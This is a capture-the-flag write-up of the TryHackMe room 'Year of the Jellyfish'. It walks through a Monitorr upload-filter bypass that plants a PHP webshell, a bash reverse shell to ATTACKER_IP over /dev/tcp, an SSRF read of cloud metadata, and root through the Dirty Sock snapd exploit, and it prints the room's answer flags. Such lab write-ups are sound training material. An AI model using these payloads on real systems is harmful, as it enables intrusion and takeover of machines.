---
title: "TryHackMe Year of the Jellyfish: Monitorr Bypass to Dirty Sock Root"
date: 2026-12-30T16:20:00+05:30
lastmod: 2026-12-30T16:20:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-jellyfish/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - boot2root
  - Monitorr
  - Dirty Sock
  - snapd
  - CVE-2019-7304
  - file upload bypass
  - privilege escalation
  - Jellyfin
  - reverse shell

draft: false
description: "Year of the Jellyfish TryHackMe boot2root: bypass the Monitorr upload filter with an isHuman cookie and a .gif.phtml webshell, then snapd Dirty Sock to root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Year of the Jellyfish |![Year of the Jellyfish room icon](https://cdn-images.tryhackme.com/room-icons/31effaad1c9a1bccf77986649df555f0.png)|

Year of the Jellyfish is a hard boot2root by MuirlandOracle, built from a real competition box. It is a good lesson in not taking the room description at face value: it tells you the machine "deploys with a public IP" and warns you about enumerating public addresses too fast, and most of that is misdirection. The real path is a hardened Monitorr upload that still has a gap, followed by an old enough snapd for Dirty Sock. If you like offensive web-to-root chains, the [Smag Grotto writeup](/post/thm-room-smaggrotto/) is a good companion read.

Two answers to collect: **Flag 1** and the **Root Flag**, both in the standard `THM{...}` shape.

## Recon: scan the lab IP, and scan it slowly

The room makes a point about the box having a public IP and about ISPs disliking fast scans. The useful takeaway is simpler than it sounds: scan the lab IP, but scan it slowly. A fast top-ports scan gets you firewall-dropped and the interesting ports read back as filtered. A full, rate-limited SYN scan tells the truth.

```
  nmap -sS -Pn -n -p- --open --max-rate 400 10.48.112.68
  21/tcp    open  ftp
  22/tcp    open  ssh        OpenSSH 5.9p1   (a honeypot, see /opt/ssh-honeypot)
  80/tcp    open  http       redirect to https://robyns-petshop.thm/
  443/tcp   open  ssl/http   Apache, Pico CMS "Robyn's Pet Shop"
  8000/tcp  open  http-alt   "under construction" dev page
  8096/tcp  open  unknown    Jellyfin 10.7.2
  22222/tcp open  ssh        OpenSSH 7.6p1   (the real SSH)
```

The two ports a quick scan hides, **8096** and **22222**, are the ones that matter later. The TLS certificate on 443 is a multi-domain cert, so it hands you the virtual hosts to add to `/etc/hosts`:

```
  Subject: commonName=robyns-petshop.thm
  Subject Alternative Name: DNS:robyns-petshop.thm, DNS:monitorr.robyns-petshop.thm,
                            DNS:beta.robyns-petshop.thm, DNS:dev.robyns-petshop.thm
```

![Full slow scan of the lab IP showing the hidden Jellyfin and SSH ports, plus the Jellyfin version](/img/thm-jellyfish/01-recon.png)

## Two rabbit holes worth naming

Before the real foothold, the box spends your time on two dead ends. It is worth being honest about them, because recognising a rabbit hole quickly is most of the skill here.

**The public IP.** The description nudges you toward hunting the machine's public address and attacking it from the internet. The `monitorr` subdomain runs Monitorr 1.7.6m, and its upload replies `You are an exploit` to anything from the VPN range, which reinforces the idea that you need to come from outside. The Jellyfin SSRF (below) made it cheap to settle this. I pointed it at the instance metadata service and read the network facts directly:

```
  http://169.254.169.254/latest/meta-data/local-ipv4   -> 10.48.112.68
  http://169.254.169.254/latest/meta-data/public-ipv4  -> 404 (no address)
```

There is no Elastic IP. The box egresses through a shared NAT, so there is nothing public to find and nothing public to attack. The "public IP" story is flavour.

**Jellyfin 10.7.2.** The obvious CVE here is the arbitrary file read (CVE-2021-21402), but that technique relies on a backslash path separator that only traverses on Windows, and this host is Linux, so the `..%2f` and `..%5c` variants just return "Error processing request" at every depth. The SSRF (CVE-2021-29490) in the remote-image proxy is real and returns the fetched body, which is how I read the metadata above, but it is GET only and cannot help with the Monitorr upload. Jellyfin is a side quest.

{{< ad >}}

## Foothold: the Monitorr upload filter and the isHuman cookie

Monitorr 1.7.6m has a well-known unauthenticated upload RCE (CVE-2020-28871), but the author hardened this copy. Two checks sit in front of it, and both have to be satisfied.

The first is a cookie gate. The dashboard sets `isHuman=1`, and the modified `upload.php` rejects any request without it. That rejection is the `You are an exploit` message, and it fires regardless of user agent, headers, or payload, which is exactly why it reads like a source-IP block when it is not. Add the cookie and the message disappears.

The second is an extension and content filter. A plain `.php` is blocked, and so are `.phtml`, `.phar`, `.pht`, `.php5`, and the usual list, each coming back as "is not an image". The gap is a double extension: a name like `shell.gif.phtml` contains the image extension the filter looks for, while the real trailing extension still executes as PHP under Apache. Feed it a real GIF header so the image check passes, and append the payload.

```
  # without the cookie, any upload is refused:
  curl -k -A Mozilla/5.0 https://monitorr.robyns-petshop.thm/assets/php/upload.php \
       -F 'fileToUpload=@evil.php;type=image/gif'
  ->  You are an exploit.  ERROR: evil.php was not uploaded.

  # with isHuman=1 and a name.gif.phtml double extension, it lands:
  curl -k -A Mozilla/5.0 -b isHuman=1 https://monitorr.robyns-petshop.thm/assets/php/upload.php \
       -F 'fileToUpload=@evil.gif.phtml;type=image/gif'
  ->  File evil.gif.phtml has been uploaded to: ../data/usrimg/evil.gif.phtml
```

![The upload gate rejecting a request with no cookie, then accepting the gif.phtml double extension once the isHuman cookie is set](/img/thm-jellyfish/04-bypass.png)

The uploaded file lands in `assets/data/usrimg/` and runs as PHP. Requesting it with a command in the query string gives code execution as `www-data`, and the first flag is sitting in the web root:

```
  curl -k -b isHuman=1 'https://monitorr.robyns-petshop.thm/assets/data/usrimg/shell.gif.phtml?c=id;cat+/var/www/flag1.txt'
  uid=33(www-data) gid=33(www-data) groups=33(www-data)
  THM{MjBkOTMyZDgzNGZmOGI0Y2I5NTljNGNl}
```

**Flag 1 is `THM{MjBkOTMyZDgzNGZmOGI0Y2I5NTljNGNl}`.**

![Monitorr RCE as www-data on the petshop host, with Flag 1 read from the web root](/img/thm-jellyfish/02-foothold.png)

## Mapping the host for privilege escalation

A reverse shell makes the next step easier. The box filters outbound traffic down to a few ports (443, 445, 80, 25, 53), so the callback goes to one of those. From the webshell:

```
  setsid bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1' &
```

Running `setsid` and backgrounding it matters: it detaches the shell from the PHP request so it survives when the HTTP connection closes. With a stable shell, the host enumerates quickly. The one real user is **robyn**, and the group membership is the interesting part:

```
  id robyn
  uid=1000(robyn) ... groups=1000(robyn),4(adm),27(sudo),46(plugdev),109(lxd),115(lpadmin)
```

There is a basic-auth hash at `/etc/apache2/htpasswd` (`robyn:$apr1$...`) that does not crack, and `robyn` sits in both `sudo` and `lxd`, either of which could reach root. But there is a faster route that does not need robyn at all.

## Root: snapd is old enough for Dirty Sock

The kernel is 4.15 and snapd is 2.32.5, which is before the 2.37 fix for CVE-2019-7304, the snapd local privilege escalation known as Dirty Sock. It works from any local account, `www-data` included, by talking to the snapd API socket and installing a snap whose install hook creates a sudo-capable user.

```
  www-data@petshop:/tmp$ python3 dirty_sockv2.py
  [+] Installing the trojan snap (and sleeping 8 seconds)...
  Success! You can now `su` to the following account and use sudo:
     username: dirty_sock
     password: dirty_sock
```

From there it is a short hop to the root flag:

```
  su dirty_sock          # password: dirty_sock
  sudo -s                # password: dirty_sock
  id
  uid=0(root) gid=0(root) groups=0(root)
  cat /root/root.txt
  THM{YjMyZTkwYzZhM2U5MGEzZDU2MDc1NTMx}
```

**The Root Flag is `THM{YjMyZTkwYzZhM2U5MGEzZDU2MDc1NTMx}`.**

![Dirty Sock creating the dirty_sock account, then su and sudo to a root shell with both flags](/img/thm-jellyfish/03-root.png)

## Two things worth keeping

**A room's framing can be the trap.** "Deploys with a public IP" sent me hunting an address that does not exist, and a public-looking rejection message (`You are an exploit`) sold the same story. One cheap metadata read through the SSRF settled both questions in seconds. When a box keeps steering you somewhere expensive, it is worth spending a minute to prove the premise before you commit hours to it. And when the description talks about scan speed, read it as "scan the lab IP slowly" rather than "go find something else to scan".

**A patched CVE can still be exploitable when the patch is homemade.** Monitorr's public upload bug was fixed upstream, but the author re-added a custom gate (an `isHuman` cookie) and a custom extension filter, and the filter only checked that an image extension appeared in the name. A `name.gif.phtml` satisfies the check and still executes. Custom allow and deny logic bolted in front of a known bug is a classic place to look for the one case the author did not think of.

Room solved 100%: 1 task, 2 answers.
